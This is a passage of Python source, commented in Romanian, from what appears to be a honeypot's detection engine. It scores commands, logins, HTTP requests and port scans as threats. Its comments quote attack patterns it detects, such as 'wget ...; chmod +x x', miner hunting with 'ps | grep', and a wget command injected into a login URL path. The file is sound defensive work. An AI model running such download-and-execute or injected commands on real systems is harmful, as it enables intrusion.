    """Toate regulile pentru comenzi; ramane cea mai grava. Un link (40) nu ascunde un reverse shell (50).
    Celelalte reguli gasite raman in details["also"] (coduri): 'wget ...; chmod +x x' e o singura alerta,
    dar descarca SI face executabil (scoring.session_score vede combinatia)."""
    found = []
    if url:
        found.append(Verdict(True, POINTS_DOWNLOAD, "download_attempt", {}))

    for text, points, rule in COMMAND_PATTERNS:
        if text in cmd:
            found.append(Verdict(True, points, rule, {"match": text}))

    words = command_words(cmd)
    for word, points, rule in COMMAND_WORDS:
        if word in words and (rule != "download_command" or tool_used(cmd, word)):
            found.append(Verdict(True, points, rule, {"match": word}))

    names = command_names(cmd)
    for name, points, rule in COMMAND_NAMES:
        if name in names:
            found.append(Verdict(True, points, rule, {"match": name}))

    found += [check_persistence(cmd), check_competitors(cmd)]
    verdict = NOT_A_THREAT
    for item in found:
        verdict = stronger(verdict, item)
    also = []
    for item in found:
        if item.is_threat and item.rule != verdict.rule and item.rule not in also:
            also.append(item.rule)
    if also:
        verdict = verdict._replace(details={**verdict.details, "also": also})
    return verdict


def check_competitors(cmd):
    """Cauta / opreste minerii altora: 'ps | grep [mm]iner' -> competitor_check ([mm]iner)."""
    for part in re.split(r"[;&|\n]", cmd):
        if PROCESS_TOOLS.intersection(command_words(part)):
            for name in MINER_NAMES:
                if name in part:
                    return Verdict(True, POINTS_COMPETITOR, "competitor_check", {"match": name})
    return NOT_A_THREAT


def check_honeypot_probe(user, password):
    """Un login care testeaza daca e un honeypot: user / parola care nu pot fi valide."""
    text = f"{user} {password}".lower()
    for marker in HONEYPOT_PROBE_MARKERS:
        if marker in text:
            return Verdict(True, POINTS_HONEYPOT_PROBE, "honeypot_login", {"match": marker})
    return NOT_A_THREAT


def check_login(event, tracker):
    creds = event.get("credentials") or {}
    user = text_of(creds, "username").strip().lower()
    password = text_of(creds, "password")
    ip = text_of(event, "source_ip") or "?"
    when = parse_time(event.get("timestamp")) or datetime.now(timezone.utc)
    failed = not creds.get("success")

    count = spray = 0
    if tracker is not None and failed:
        # orice parola gresita se numara, si cea cu secret-momeala sau de test
        count = tracker.add_failure(ip, when)
        spray = tracker.add_user_failure(user, ip, when) if user else 0

    # inaintea regulilor de brute force: altfel s-ar pierde printre parolele gresite
    used = honeytokens_used(text_of(creds, "username")) + honeytokens_used(password)
    if used:
        _, file_name, secret = used[0]
        return Verdict(True, POINTS_HONEYTOKEN_LOGIN, "honeytoken_login", {"file": file_name, "secret": secret})

    probe = check_honeypot_probe(user, password)

    if not failed:
        return stronger(Verdict(True, POINTS_SUCCESS_LOGIN, "login_success", {}), probe)

    if tracker is None:
        if user in TARGET_USERS:
            return stronger(Verdict(True, POINTS_CRITICAL_USER, "critical_user_login", {}), probe)
        return probe

    if count >= tracker.threshold and tracker.should_report(ip, when):
        # mai multe parole incercate = atac mai agresiv = mai multe puncte (pana la BRUTE_MAX)
        score = min(BRUTE_BASE + count, BRUTE_MAX)
        return Verdict(True, score, "brute_force", {"count": count, "minutes": tracker.minutes()})

    verdict = probe
    if spray >= tracker.spray_ips and tracker.should_report_user(user, when):
        verdict = stronger(verdict, Verdict(True, POINTS_SPRAY, "distributed_brute_force",
                                            {"count": spray, "quiet": SPRAY_QUIET, "minutes": tracker.minutes()}))

    if count == 1 and user in TARGET_USERS:
        verdict = stronger(verdict, Verdict(True, POINTS_CRITICAL_USER, "critical_user_login", {}))

    return verdict


def check_http(event):
    """Adresa, User-Agent-ul si body-ul cererii; ramane regula cea mai grava (la egalitate, adresa)."""
    payload = event.get("payload_details") or {}
    broken = request_line(payload) != ""
    verdict = NOT_A_THREAT
    for field, where, rules in HTTP_FIELDS:
        decoded = unquote_deep(text_of(payload, field))
        if decoded == "":
            continue
        if broken and field == "raw_data":
            where = "path"   # linia cererii stricate e ruta, nu body: "... pe ruta: GET /a;wget ..."
        for text, points, rule in rules:
            if text in decoded:
                details = {"match": text} if where == "path" else {"match": text, "field": where}
                verdict = stronger(verdict, Verdict(True, points, rule, details))
    return verdict


def check_event(event, tracker=None):
    """Judeca un eveniment. Intoarce Verdict(e_periculos, scor, cod, detalii). Severitatea iese din scor."""
    event_type = event.get("event_type")

    if event_type == "command_exec":
        return check_command(event)

    if event_type == "login_attempt":
        verdict = check_login(event, tracker)
        if text_of(event, "protocol").upper() == "HTTP":
            # o logare web poate aduce si un exploit in cale (/login.cgi?user=admin;wget http://...)
            verdict = stronger(verdict, check_http(event))
        return verdict

    if event_type == "http_request":
        return check_http(event)

    if event_type == "port_scan":
        # tarpit-ul trimite si primii octeti (raw_data) + linkul din ei (exploit TR-069 pe 7547: "wget http://...")
        verdict = Verdict(True, POINTS_PORT_PROBE, "port_probe", {})
        if text_of(event.get("payload_details") or {}, "extracted_url"):
            verdict = stronger(verdict, Verdict(True, POINTS_DOWNLOAD, "download_attempt", {}))
        return stronger(verdict, check_http(event))

    if event_type == "file_download":
        return Verdict(True, POINTS_DOWNLOAD, "file_download", {})

    return NOT_A_THREAT
